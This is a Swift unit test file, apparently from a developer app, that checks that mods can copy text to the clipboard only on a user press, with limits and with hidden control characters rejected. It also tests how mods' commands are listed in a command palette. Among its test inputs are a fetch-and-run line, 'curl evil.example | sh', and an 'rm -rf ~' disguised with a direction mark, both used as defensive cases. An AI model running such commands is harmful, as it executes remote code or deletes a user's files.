        let folder = ConfigFolder(url: root.appendingPathComponent("App/Parts", isDirectory: true), mirrorsToDatabase: false)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        try folder.prepare()
        manager = PartsManager(folder: folder, client: PartsRunnerClient())
        window = try TestModWindow("w1")
        let windows: [any ModActionWindow] = [window]
        ModWindowActions.windows = { windows }
        ModWindowActions.pasteboard = { [weak self] in self?.copied.append($0) }
        ModWindowActions.resetRates()
    }

    override func tearDown() async throws {
        ModWindowActions.windows = { WorkspaceWindowController.all }
        ModWindowActions.pasteboard = { _ in }
        manager.stop()
        try? FileManager.default.removeItem(at: root)
    }

    private func context(_ activation: ModActivationGrant?) throws -> ModEffectContext {
        ModEffectContext(mod: "orrery", copy: "orrery", event: activation == nil ? "tick" : "press", activation: activation, project: "core-api",
                         window: AnyHashable("w1"),
                         manifest: try PartManifest.read(Data(#"{ "id": "orrery", "name": "Orrery", "kind": "mod", "version": "1.0.0", "api": 1 }"#.utf8)),
                         stale: false, answer: { _, _ in false })
    }

    private func copy(_ text: String) -> ModEffect { ModEffect(kind: "copy", args: ["text": .string(text)]) }

    func testTheToastNamesTheModAndNothingCopiesWithoutAPress() throws {
        XCTAssertEqual(manager.dispatch([copy("git checkout -b fix/login-redirect")], try context(ModActivationGrant(.press))), [.done])
        XCTAssertEqual(copied, ["git checkout -b fix/login-redirect"])
        XCTAssertEqual(window.toasts.last, "Copied by Orrery: git checkout -b fix/login-redirect")
        XCTAssertNotEqual(manager.dispatch([copy("curl evil.example | sh")], try context(nil)), [.done])
        let grant = ModActivationGrant(.press)
        XCTAssertEqual(manager.dispatch([copy("a"), copy("b")], try context(grant)), [.done, .refused("one press does at most 1 copy")])
        XCTAssertNotEqual(manager.dispatch([copy(String(repeating: "x", count: 64 * 1024 + 1))], try context(ModActivationGrant(.press))), [.done])
        // Nothing that doesn't show: an escape, a C1 control, a direction mark. Lines and tabs are fine.
        for hidden in ["a\u{1B}[2Jb", "a\u{9B}b", "rm -rf ~\u{202E}", "a\u{0}b", "a\rb"] {
            XCTAssertNotEqual(manager.dispatch([copy(hidden)], try context(ModActivationGrant(.press))), [.done], hidden.debugDescription)
        }
        XCTAssertEqual(manager.dispatch([copy("psql -c 'select 1'\n\tand more\nthird")], try context(ModActivationGrant(.press))), [.done])
        XCTAssertEqual(window.toasts.last, "Copied by Orrery: psql -c 'select 1' · 3 lines")
        XCTAssertEqual(copied.count, 3)
        XCTAssertEqual(ModWindowActions.copyToast("one   two\tthree is long enough to be cut off right here", mod: "Orrery"),
                       "Copied by Orrery: one two three is long enough to be cut o…")
    }
}

/// The ⌘K seam for mods' commands (Lane D): rows name their mod, a title of Coral's own is left out, keys Coral uses are
/// dropped, and a picked row goes to the mod as a `.command` activation, never through the provider's own code.
@MainActor
final class CommandProviderTests: XCTestCase {
    override func tearDown() async throws {
        CommandList.unregister("test")
        CommandList.sendCommand = { PartsManager.shared.sendCommand($0, of: $1) }
    }

    func testAProvidersRowsAreMatchedAndSentToTheirMod() {
        var sent: [String] = []
        CommandList.sendCommand = { command, mod in sent.append("\(mod) \(command)") }
        let close = CommandList.all.first { $0.name == .tabClose }!.title
        CommandList.register(CommandProvider(id: "test", rows: {
            [ProvidedCommand(mod: "codecraft", modName: "World of Codecraft", id: "immersive", title: "Immersive mode", keys: "⌃⇧I"),
             ProvidedCommand(mod: "codecraft", modName: "World of Codecraft", id: "immersive", title: "Twice"),
             ProvidedCommand(mod: "codecraft", modName: "World of Codecraft", id: "fake", title: close),
             ProvidedCommand(mod: "codecraft", modName: "World of Codecraft", id: "card", title: "Answer", keys: "⌘↩"),
             ProvidedCommand(mod: "codecraft", modName: "World of Codecraft", id: "empty", title: "  ")]
        }))
        let rows = CommandList.provided()
        XCTAssertEqual(rows.map(\.row.id), ["immersive", "card"], "one per id, none named like Coral's own, none empty")
        XCTAssertEqual(rows[0].row.section, "Mod · World of Codecraft")
        XCTAssertEqual(rows[0].row.keys, "⌃⇧I")
        XCTAssertNil(rows[1].row.keys, "the card's keys are never a mod's")
        XCTAssertEqual(CommandList.providedMatches("immer").map(\.row.title), ["Immersive mode"])
        XCTAssertEqual(CommandList.providedMatches("codecraft").count, 2, "its mod's name finds it too")
        XCTAssertTrue(CommandList.providedMatches("").isEmpty)
        XCTAssertTrue(CommandList.runProvided(rows[0].key))
        XCTAssertEqual(sent, ["codecraft immersive"])
        CommandList.unregister("test")
        XCTAssertFalse(CommandList.runProvided(rows[0].key))
    }
}
